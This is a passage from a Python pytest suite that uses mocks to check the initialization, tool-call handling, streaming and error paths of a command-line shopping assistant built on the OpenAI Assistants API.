         patch('builtins.print') as mock_print:

        # Import app module
        import importlib
        import app
        importlib.reload(app)

        # Run main block
        try:
            app.run_main_block()
        except SystemExit:
            pass  # Expected exit

        # Verify error messages were printed
        mock_print.assert_any_call("Error during initialization: Message creation error")
        mock_print.assert_any_call("Error: Application not properly initialized")

def test_main_block_with_run_creation_error():
    """Test main block with run creation error"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.messages.create.return_value = MagicMock()
    mock_client.beta.threads.runs.create.side_effect = Exception("Run creation error")

    mock_openai = MagicMock()
    mock_openai.return_value = mock_client

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('builtins.print') as mock_print:

        # Import app module
        import importlib
        import app
        importlib.reload(app)

        # Run main block
        try:
            app.run_main_block()
        except SystemExit:
            pass  # Expected exit

        # Verify error messages were printed
        mock_print.assert_any_call("Error during initialization: Run creation error")
        mock_print.assert_any_call("Error: Application not properly initialized")

def test_handle_requires_action_with_key_error():
    """Test handle_requires_action with KeyError"""
    handler = EventHandler()
    handler.test_mode = True
    mock_tool = MagicMock()
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = json.dumps({})  # Missing Name argument
    mock_tool.id = "test_id"
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    handler.handle_requires_action(mock_data, "run_123")
    assert len(handler.tool_outputs) == 1
    assert "Product not found." in handler.tool_outputs[0]["output"]

def test_handle_requires_action_with_attribute_error():
    """Test handle_requires_action with AttributeError"""
    handler = EventHandler()
    handler.test_mode = True
    mock_tool = MagicMock()
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = json.dumps({"Name": None})  # None name will raise AttributeError
    mock_tool.id = "test_id"
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    try:
        handler.handle_requires_action(mock_data, "run_123")
    except AttributeError:
        pass  # Expected error
    assert len(handler.tool_outputs) == 0

def test_handle_requires_action_with_missing_function():
    """Test handle_requires_action with missing function attribute"""
    handler = EventHandler()
    handler.test_mode = True
    mock_tool = MagicMock()
    mock_tool.id = "test_id"
    mock_tool.function = None  # Set function to None instead of deleting it
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    handler.handle_requires_action(mock_data, "run_123")
    assert len(handler.tool_outputs) == 0

def test_handle_requires_action_with_empty_tool_calls():
    """Test handle_requires_action with empty tool calls"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = True
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = []
    
    handler.handle_requires_action(mock_data, "run_123")
    assert len(handler.tool_outputs) == 0

def test_submit_tool_outputs_with_stream_error():
    """Test submit_tool_outputs with stream error"""
    handler = EventHandler(test_mode=True)
    handler.current_run = MagicMock()
    handler.current_run.thread_id = "thread_123"
    handler.current_run.id = "run_123"
    
    with patch('app.client') as mock_client:
        mock_client.beta.threads.runs.submit_tool_outputs_stream.side_effect = Exception("Stream error")
        try:
            handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")
        except Exception:
            pass  # Expected error

def test_handle_requires_action_with_none_tool_calls():
    """Test handle_requires_action with None tool_calls"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = True
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = None
    
    handler.handle_requires_action(mock_data, "run_123")
    assert len(handler.tool_outputs) == 0

def test_handle_requires_action_with_none_tool():
    """Test handle_requires_action with None tool"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = True
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [None]
    
    handler.handle_requires_action(mock_data, "run_123")
    assert len(handler.tool_outputs) == 0

def test_handle_requires_action_with_none_arguments():
    """Test handle_requires_action with None arguments"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = True
    mock_tool = MagicMock()
    mock_tool.id = "test_id"
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = None
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    handler.handle_requires_action(mock_data, "run_123")
    assert len(handler.tool_outputs) == 0

def test_handle_requires_action_with_invalid_json_string():
    """Test handle_requires_action with invalid JSON string"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = True
    mock_tool = MagicMock()
    mock_tool.id = "test_id"
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = "invalid json"
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    with pytest.raises(json.JSONDecodeError):
        handler.handle_requires_action(mock_data, "run_123")

def test_main_block_with_assistant_creation_error():
    """Test main block with assistant creation error"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.side_effect = Exception("Assistant creation error")

    mock_openai = MagicMock()
    mock_openai.return_value = mock_client

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('builtins.print') as mock_print:

        # Import app module
        import importlib
        import app
        importlib.reload(app)

        # Run main block
        try:
            app.run_main_block()
        except SystemExit:
            pass  # Expected exit

        # Verify error messages were printed
        mock_print.assert_any_call("Error during initialization: Assistant creation error")
        mock_print.assert_any_call("Error: Application not properly initialized")

def test_main_block_with_thread_creation_error():
    """Test main block with thread creation error"""
    mock_client = MagicMock()
    mock_client.beta.threads.create.side_effect = Exception("Thread creation error")

    mock_openai = MagicMock()
    mock_openai.return_value = mock_client

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('builtins.print') as mock_print:

        # Import app module
        import importlib
        import app
        importlib.reload(app)

        # Run main block
        try:
            app.run_main_block()
        except SystemExit:
            pass  # Expected exit

        # Verify error messages were printed
        mock_print.assert_any_call("Error during initialization: Thread creation error")
        mock_print.assert_any_call("Error: Application not properly initialized")

def test_main_block_with_successful_completion():
    """Test main block with successful completion"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    mock_openai = MagicMock()
    mock_openai.return_value = mock_client

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["END"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"):

        # Import app module
        import importlib
        import app
        importlib.reload(app)

        # Run main block
        app.run_main_block()

        # Verify that client methods were called
        mock_client.beta.threads.create.assert_called_once()
        mock_client.beta.assistants.create.assert_called_once()

def test_on_event_with_requires_action():
    """Test on_event method with requires_action event"""
    handler = EventHandler()
    mock_event = MagicMock()
    mock_event.event = "thread.run.requires_action"
    mock_event.data = MagicMock()
    mock_event.data.id = "run_123"
    
    # Mock handle_requires_action to verify it's called
    with patch.object(handler, 'handle_requires_action') as mock_handle:
        handler.on_event(mock_event)
        mock_handle.assert_called_once_with(mock_event.data, "run_123")

def test_main_block_with_keyboard_interrupt():
    """Test main block with KeyboardInterrupt during input"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=KeyboardInterrupt), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        try:
            app.run_main_block()
        except SystemExit:
            pass

        mock_print.assert_any_call("Error during initialization: ")
        mock_print.assert_any_call("Error: Application not properly initialized")

def test_main_block_with_empty_catalog():
    """Test main block with empty catalog"""
    mock_client = MagicMock()

    with patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[]), \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        try:
            app.run_main_block()
        except SystemExit:
            pass

        mock_print.assert_any_call("Error: Application not properly initialized")

def test_main_block_with_none_client():
    """Test main block with None client"""
    with patch('app.init_client', return_value=None), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('app.client', new=None), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        try:
            app.run_main_block()
        except SystemExit:
            pass

        mock_print.assert_any_call("Error: Application not properly initialized")

def test_submit_tool_outputs_without_test_mode():
    """Test submit_tool_outputs without test mode but with current run"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = False  # Explicitly set to false to test non-test mode behavior
    handler.current_run = MagicMock()
    handler.current_run.thread_id = "thread_123"
    handler.current_run.id = "run_123"
    handler.client = MagicMock()  # Add mock client
    handler.client.beta = MagicMock()
    handler.client.beta.threads = MagicMock()
    handler.client.beta.threads.runs = MagicMock()

    mock_stream = MagicMock()
    mock_stream.text_deltas = ["delta1", "delta2"]
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    handler.client.beta.threads.runs.submit_tool_outputs_stream.return_value = mock_stream
    handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")
    handler.client.beta.threads.runs.submit_tool_outputs_stream.assert_called_once()

def test_handle_requires_action_with_test_mode():
    """Test handle_requires_action with test mode enabled"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = True
    mock_tool = MagicMock()
    mock_tool.id = "test_id"
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = json.dumps({"Name": "test"})
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    with patch.object(handler, 'submit_tool_outputs') as mock_submit:
        handler.handle_requires_action(mock_data, "run_123")
        mock_submit.assert_not_called()

def test_main_block_with_initialization_error():
    """Test main block with initialization error"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', side_effect=Exception("Initialization error")), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        try:
            app.run_main_block()
        except SystemExit:
            pass

        mock_print.assert_any_call("Error during initialization: Initialization error")

def test_main_block_with_catalog_load_error():
    """Test main block with catalog load error"""
    mock_client = MagicMock()

    with patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', side_effect=Exception("Catalog load error")), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[]), \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        try:
            app.run_main_block()
        except SystemExit:
            pass

        mock_print.assert_any_call("Error during initialization: Catalog load error")

def test_main_block_with_stream_completion():
    """Test main block with successful stream completion"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["test query", "END"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"):

        import importlib
        import app
        importlib.reload(app)

        app.run_main_block()

        # Verify that all expected methods were called
        mock_client.beta.threads.create.assert_called_once()
        mock_client.beta.assistants.create.assert_called_once()
        mock_client.beta.threads.messages.create.assert_called_once()
        mock_client.beta.threads.runs.create.assert_called_once()
        mock_client.beta.threads.runs.stream.assert_called_once()

def test_handle_requires_action_with_all_tool_types():
    """Test handle_requires_action with all tool types"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = True
    
    # Create mock tools for all tool types
    mock_info_tool = MagicMock()
    mock_info_tool.id = "info_id"
    mock_info_tool.function = MagicMock()
    mock_info_tool.function.name = "get_product_info"
    mock_info_tool.function.arguments = json.dumps({"Name": "test"})
    
    mock_stock_tool = MagicMock()
    mock_stock_tool.id = "stock_id"
    mock_stock_tool.function = MagicMock()
    mock_stock_tool.function.name = "get_product_stock"
    mock_stock_tool.function.arguments = json.dumps({"Name": "test"})
    
    mock_all_tool = MagicMock()
    mock_all_tool.id = "all_id"
    mock_all_tool.function = MagicMock()
    mock_all_tool.function.name = "get_all_products"
    mock_all_tool.function.arguments = json.dumps({"Name": ""})
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [
        mock_info_tool,
        mock_stock_tool,
        mock_all_tool
    ]
    
    with patch('app.catalog', [{"Name": "test", "Description": "test desc", "Price": 100, "Stock_availability": 10}]):
        handler.handle_requires_action(mock_data, "run_123")
        
        assert len(handler.tool_outputs) == 3
        assert any("The product is test" in output["output"] for output in handler.tool_outputs)
        assert any("is in stock with availability: 10" in output["output"] for output in handler.tool_outputs)
        assert any("The available products are: test" in output["output"] for output in handler.tool_outputs)

def test_main_block_with_complete_flow():
    """Test main block with a complete flow including all possible paths"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1", "query2", "END"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"):

        import importlib
        import app
        importlib.reload(app)

        app.run_main_block()

        # Verify that all expected methods were called
        assert mock_client.beta.threads.create.call_count == 1
        assert mock_client.beta.assistants.create.call_count == 1
        assert mock_client.beta.threads.messages.create.call_count == 2
        assert mock_client.beta.threads.runs.create.call_count == 2
        assert mock_client.beta.threads.runs.stream.call_count == 2

def test_main_block_with_exception_in_stream():
    """Test main block with an exception during stream processing"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock(side_effect=Exception("Stream processing error"))
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1", "END"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        try:
            app.run_main_block()
        except SystemExit:
            pass

        mock_print.assert_any_call("Error during initialization: Stream processing error")

def test_handle_requires_action_with_exception_handling():
    """Test handle_requires_action with various exception handling paths"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = True
    
    # Test KeyError handling
    mock_tool = MagicMock()
    mock_tool.id = "test_id"
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = json.dumps({})  # Missing Name argument
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    with pytest.raises(KeyError) as exc_info:
        handler.handle_requires_action(mock_data, "run_123")
    assert "Missing required 'Name' argument" in str(exc_info.value)
    
    # Test AttributeError handling
    mock_tool.function.arguments = json.dumps({"Name": None})
    with pytest.raises(AttributeError):
        handler.handle_requires_action(mock_data, "run_123")

def test_submit_tool_outputs_with_no_stream():
    """Test submit_tool_outputs when stream is not available"""
    handler = EventHandler(test_mode=True)
    handler.current_run = MagicMock()
    handler.current_run.thread_id = "thread_123"
    handler.current_run.id = "run_123"
    
    with patch('app.client') as mock_client:
        mock_client.beta.threads.runs.submit_tool_outputs_stream = None
        try:
            handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")
        except AttributeError:
            pass  # Expected error

def test_main_block_with_assistant_tools():
    """Test main block with assistant tools configuration"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    with patch('app.client', new=mock_client), \
         patch('app.test_mode', True), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1", "end"]):
        import app
        app.run_main_block()

        mock_client.beta.threads.create.assert_called_once()
        mock_client.beta.assistants.create.assert_called_once()
        mock_client.beta.threads.messages.create.assert_called_once()
        mock_client.beta.threads.runs.create.assert_called_once()
        mock_client.beta.threads.runs.stream.assert_called_once()

def test_main_block_with_multiple_runs():
    """Test main block with multiple runs and proper cleanup"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1", "query2", "query3", "END"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"):

        import importlib
        import app
        importlib.reload(app)

        app.run_main_block()

        # Verify multiple runs were created and handled
        assert mock_client.beta.threads.messages.create.call_count == 3
        assert mock_client.beta.threads.runs.create.call_count == 3
        assert mock_client.beta.threads.runs.stream.call_count == 3

def test_main_block_with_system_exit():
    """Test main block with system exit"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"

    mock_client = MagicMock()
    mock_client.beta.threads.create.side_effect = SystemExit()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        with pytest.raises(SystemExit):
            app.run_main_block()

def test_submit_tool_outputs_with_stream_none(event_handler):
    """Test submit_tool_outputs when stream is None"""
    event_handler.test_mode = False
    event_handler.current_run = MagicMock()
    event_handler.current_run.thread_id = "thread_123"
    event_handler.current_run.id = "run_123"
    event_handler.client.beta.threads.runs.submit_tool_outputs_stream.return_value = None

    with pytest.raises(AttributeError):
        event_handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")

def test_main_block_with_full_assistant_config():
    """Test main block with full assistant configuration"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1", "END"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        app.run_main_block()

        # Verify assistant creation with all tools
        mock_client.beta.assistants.create.assert_called_once()
        call_args = mock_client.beta.assistants.create.call_args[1]
        assert call_args["name"] == "Shopping Assistant"
        assert call_args["model"] == "gpt-4"
        assert len(call_args["tools"]) == 3  # Should have all three tools
        tool_names = [tool["function"]["name"] for tool in call_args["tools"]]
        assert "get_product_info" in tool_names
        assert "get_product_stock" in tool_names
        assert "get_all_products" in tool_names

def test_main_block_with_cleanup():
    """Test main block with proper cleanup on exit"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1", "END"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('sys.exit') as mock_exit:

        import importlib
        import app
        importlib.reload(app)

        app.run_main_block()

        # Verify that sys.exit was called
        mock_exit.assert_called_once_with(0)

def test_main_block_with_error_exit():
    """Test main block with error exit"""
    mock_client = MagicMock()
    mock_client.beta.threads.create.side_effect = Exception("Initialization failed")

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('sys.exit') as mock_exit:

        import importlib
        import app
        importlib.reload(app)

        try:
            app.run_main_block()
        except SystemExit:
            pass

        # Verify that sys.exit was called with error code
        mock_exit.assert_called_once_with(1)

def test_submit_tool_outputs_with_stream_attribute_error(event_handler):
    """Test submit_tool_outputs when stream raises AttributeError"""
    mock_stream = MagicMock()
    mock_stream.__enter__ = MagicMock(side_effect=AttributeError("No stream"))
    mock_stream.__exit__ = MagicMock(return_value=None)

    event_handler.test_mode = False
    event_handler.current_run = MagicMock()
    event_handler.current_run.thread_id = "thread_123"
    event_handler.current_run.id = "run_123"
    event_handler.client.beta.threads.runs.submit_tool_outputs_stream.return_value = mock_stream

    with pytest.raises(AttributeError):
        event_handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")

def test_main_block_with_complete_initialization():
    """Test main block with complete initialization process"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1", "END"]), \
